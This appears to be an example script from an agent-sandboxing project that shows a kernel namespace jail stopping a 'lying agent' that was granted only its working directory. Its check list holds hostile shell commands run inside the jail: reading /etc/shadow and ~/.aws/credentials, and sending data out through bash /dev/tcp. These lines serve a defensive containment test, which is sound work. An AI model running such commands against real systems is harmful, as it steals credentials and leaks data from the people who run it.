"""Layer-3 OS sandbox: the lying-agent attack the capability plane cannot stop, stopped by the kernel.

Run: PYTHONPATH=. python examples/layer3_sandbox.py
"""

from __future__ import annotations

import os
import tempfile

from keel.sandbox.namespace import namespaces_available, run_confined


def main() -> int:
    bar = "=" * 70
    print(f"\n  Keel — Layer-3 OS Enforcement (closes the lying-agent / mis-declaration gap)\n  {bar}")
    if not namespaces_available():
        print("  unprivileged user namespaces are NOT available here — sandbox would fail CLOSED.\n")
        return 0
    work = tempfile.mkdtemp()
    with open(os.path.join(work, "report.md"), "w") as f:
        f.write("# the task's legitimate working file\n")

    print("  An agent is granted scope = its workdir. It LIES and tries to read secrets + exfiltrate.")
    print("  The capability plane gates the DECLARED resource; layer-3 gates the ACTUAL syscall.\n")

    checks = [
        ("read /etc/shadow", "cat /etc/shadow 2>/dev/null | wc -c", lambda o: o.strip() == "0", "absent in the allowlist jail"),
        ("read ~/.aws/credentials", "cat ~/.aws/credentials 2>/dev/null | wc -c", lambda o: o.strip() == "0", "absent in the jail"),
        ("exfiltrate over network", "timeout 2 bash -c 'echo x >/dev/tcp/1.1.1.1/443' 2>&1 || echo BLOCKED",
         lambda o: "BLOCKED" in o or "unreachable" in o.lower(), "network cut"),
    ]
    ok = True
    for label, cmd, predicate, note in checks:
        r = run_confined(["sh", "-c", cmd], workdir=work)
        blocked = predicate(r.stdout)
        ok = ok and blocked
        print(f"    {'BLOCKED' if blocked else 'LEAKED ':8} {label:28} ({note})")

    r = run_confined(["sh", "-c", "echo 'analysis complete' > out.txt && cat report.md out.txt"], workdir=work)
    scope_ok = "legitimate working file" in r.stdout and "analysis complete" in r.stdout
    print(f"\n    {'OK     ' if scope_ok else 'FAIL   '} legitimate in-scope work still runs and persists")

    good = ok and scope_ok
    print(f"\n  {'✓' if good else '✗'}  The kernel enforces the boundary the worker could otherwise ignore — a"
          f"\n     lying agent reads nothing and reaches no network, while real work is unaffected.\n")
    return 0 if good else 1


if __name__ == "__main__":
    raise SystemExit(main())
